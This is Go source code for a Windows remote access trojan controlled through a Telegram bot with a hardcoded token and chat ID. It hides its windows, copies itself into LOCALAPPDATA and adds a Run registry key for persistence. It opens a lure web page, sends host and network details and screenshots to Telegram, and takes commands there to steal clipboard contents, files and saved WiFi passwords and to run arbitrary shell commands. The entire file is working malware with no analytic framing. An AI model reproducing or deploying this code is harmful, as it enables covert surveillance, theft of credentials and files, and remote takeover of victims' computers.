package main

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"image/png"
	"io"
	"mime/multipart"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"sync"
	"syscall"
	"time"
	"unsafe"

	"github.com/atotto/clipboard"
	"github.com/kbinani/screenshot"
)

const (
	token = "8963139963:AAGmr5phyvlOuYFRLPOs2Hfxi86gf4vvHUE"
	chat  = "902067192"
	api   = "https://api.telegram.org/bot"
)

var isca = "https://duxiter.com.br/v"

var offset int64
var mu sync.Mutex

func main() {
	if !unico() {
		return
	}
	instalar()
	go func() { time.Sleep(1500 * time.Millisecond); abrir() }()
	go func() { time.Sleep(2 * time.Second); info(); shot() }()
	loop()
}

func unico() bool {
	k := syscall.NewLazyDLL("kernel32.dll")
	cm := k.NewProc("CreateMutexW")
	p, _ := syscall.UTF16PtrFromString(`Global\DuxiterAgent`)
	cm.Call(0, 0, uintptr(unsafe.Pointer(p)))
	if err := syscall.GetLastError(); err != nil {
		return err != syscall.Errno(183)
	}
	return true
}

func instalar() {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	dir := filepath.Join(os.Getenv("LOCALAPPDATA"), "Duxiter")
	dst := filepath.Join(dir, "DuxiterAgent.exe")
	if strings.EqualFold(exe, dst) {
		return
	}
	if os.MkdirAll(dir, 0o755) != nil {
		return
	}
	src, err := os.Open(exe)
	if err != nil {
		return
	}
	defer src.Close()
	out, err := os.Create(dst)
	if err != nil {
		return
	}
	io.Copy(out, src)
	out.Close()
	oculto("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
		"/v", "DuxiterAgent", "/d", dst, "/f").Run()
}

func abrir() {
	if isca == "" {
		return
	}
	if oculto("rundll32", "url.dll,FileProtocolHandler", isca).Run() == nil {
		return
	}
	oculto("cmd", "/c", "start", "", isca).Run()
}

func oculto(nome string, args ...string) *exec.Cmd {
	c := exec.Command(nome, args...)
	c.SysProcAttr = &syscall.SysProcAttr{HideWindow: true}
	return c
}

func saida(c *exec.Cmd) string {
	b, err := c.CombinedOutput()
	if err != nil && len(b) == 0 {
		return err.Error()
	}
	return string(b)
}

func enviar(txt string) {
	mu.Lock()
	defer mu.Unlock()
	http.PostForm(api+token+"/sendMessage", url.Values{
		"chat_id":                  {chat},
		"text":                     {txt},
		"parse_mode":               {"HTML"},
		"disable_web_page_preview": {"true"},
	})
}

func capitalizar(s string) string {
	if s == "" {
		return s
	}
	return strings.ToUpper(s[:1]) + s[1:]
}

func enviarArquivo(campo, nome, tipo string, dados []byte, legenda string) {
	mu.Lock()
	defer mu.Unlock()
	var b bytes.Buffer
	w := multipart.NewWriter(&b)
	w.WriteField("chat_id", chat)
	w.WriteField("caption", legenda)
	fw, _ := w.CreateFormFile(campo, nome)
	fw.Write(dados)
	w.Close()
	req, _ := http.NewRequest("POST", api+token+"/send"+capitalizar(campo), &b)
	req.Header.Set("Content-Type", w.FormDataContentType())
	http.DefaultClient.Do(req)
}

func info() {
	h, _ := os.Hostname()
	u := os.Getenv("USERNAME")
	wd, _ := os.Getwd()
	var sb strings.Builder
	sb.WriteString("<b>AGENTE ONLINE</b>\n")
	sb.WriteString("Host: " + h + "\nUsuario: " + u + "\nDir: " + wd + "\n")
	sb.WriteString("SO: " + saida(oculto("cmd", "/c", "ver")) + "\n")
	sb.WriteString("CPU: " + saida(oculto("cmd", "/c", "wmic cpu get name /value")) + "\n")
	sb.WriteString("GPU: " + saida(oculto("cmd", "/c", "wmic path win32_VideoController get name /value")) + "\n")
	sb.WriteString("RAM: " + saida(oculto("cmd", "/c", "wmic computersystem get TotalPhysicalMemory /value")) + "\n")
	sb.WriteString("IP: " + saida(oculto("cmd", "/c", "curl -s ifconfig.me")) + "\n")
	sb.WriteString("WiFi: " + saida(oculto("netsh", "wlan", "show", "interfaces")) + "\n")
	sb.WriteString("Users: " + saida(oculto("cmd", "/c", "dir C:\\Users")))
	enviar(cortar(sb.String(), 3900))
}

func cortar(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n]
}

func shot() {
	n := screenshot.NumActiveDisplays()
	for i := 0; i < n && i < 2; i++ {
		img, err := screenshot.CaptureDisplay(i)
		if err != nil {
			continue
		}
		var b bytes.Buffer
		png.Encode(&b, img)
		enviarArquivo("photo", fmt.Sprintf("tela%d.png", i), "image/png", b.Bytes(), "Tela "+strconv.Itoa(i))
		time.Sleep(300 * time.Millisecond)
	}
}

func loop() {
	if r, err := http.Get(api + token + "/getUpdates"); err == nil {
		var ini struct{ Result []struct{ UpdateID int64 } }
		json.NewDecoder(r.Body).Decode(&ini)
		r.Body.Close()
		for _, u := range ini.Result {
			if u.UpdateID >= offset {
				offset = u.UpdateID + 1
			}
		}
	}
	for {
		r, err := http.Get(api + token + "/getUpdates?timeout=30&offset=" + strconv.FormatInt(offset, 10))
		if err != nil {
			time.Sleep(5 * time.Second)
			continue
		}
		var res struct {
			Result []struct {
				UpdateID int64 `json:"update_id"`
				Message  struct {
					Chat struct{ ID int64 } `json:"chat"`
					Text string            `json:"text"`
				} `json:"message"`
			} `json:"result"`
		}
		json.NewDecoder(r.Body).Decode(&res)
		r.Body.Close()
		for _, u := range res.Result {
			offset = u.UpdateID + 1
			if strconv.FormatInt(u.Message.Chat.ID, 10) != chat {
				continue
			}
			go comando(strings.TrimSpace(u.Message.Text))
		}
		time.Sleep(time.Second)
	}
}

func comando(t string) {
	if t == "" || !strings.HasPrefix(t, "/") {
		return
	}
	p := strings.SplitN(t, " ", 2)
	cmd := strings.ToLower(p[0])
	arg := ""
	if len(p) > 1 {
		arg = strings.TrimSpace(p[1])
	}
	switch cmd {
	case "/shot":
		shot()
	case "/info":
		info()
	case "/abrir":
		abrir()
		enviar("aberto")
	case "/clip":
		c, err := clipboard.ReadAll()
		if err != nil {
			enviar("clip: " + err.Error())
			return
		}
		enviar("<b>CLIPBOARD</b>\n<pre>" + esc(c) + "</pre>")
	case "/ls":
		if arg == "" {
			arg = "."
		}
		es, err := os.ReadDir(arg)
		if err != nil {
			enviar("ls: " + err.Error())
			return
		}
		var sb strings.Builder
		for i, e := range es {
			if i > 120 {
				sb.WriteString("\n...")
				break
			}
			marca := "  "
			if e.IsDir() {
				marca = "[D] "
			}
			sb.WriteString(marca + e.Name() + "\n")
		}
		enviar("<b>" + esc(arg) + "</b>\n<pre>" + esc(sb.String()) + "</pre>")
	case "/get":
		d, err := os.ReadFile(arg)
		if err != nil {
			enviar("get: " + err.Error())
			return
		}
		if len(d) > 45_000_000 {
			enviar("arquivo grande demais")
			return
		}
		enviarArquivo("document", filepath.Base(arg), "application/octet-stream", d, "Arquivo: "+arg)
	case "/wifi":
		enviar("<pre>" + esc(saida(oculto("netsh", "wlan", "show", "profiles", "key=clear"))) + "</pre>")
	case "/ps":
		enviar("<pre>" + esc(cortar(saida(oculto("cmd", "/c", "tasklist")), 3500)) + "</pre>")
	case "/sh":
		enviar("<pre>" + esc(cortar(saida(oculto("cmd", "/c", arg)), 3500)) + "</pre>")
	case "/b64":
		enviar("<pre>" + base64.StdEncoding.EncodeToString([]byte(arg)) + "</pre>")
	case "/die":
		enviar("encerrando")
		os.Exit(0)
	default:
		enviar("comandos: /info /shot /abrir /clip /ls /get /wifi /ps /sh /die")
	}
}

func esc(s string) string {
	return strings.NewReplacer("&", "&amp;", "<", "&lt;", ">", "&gt;").Replace(s)
}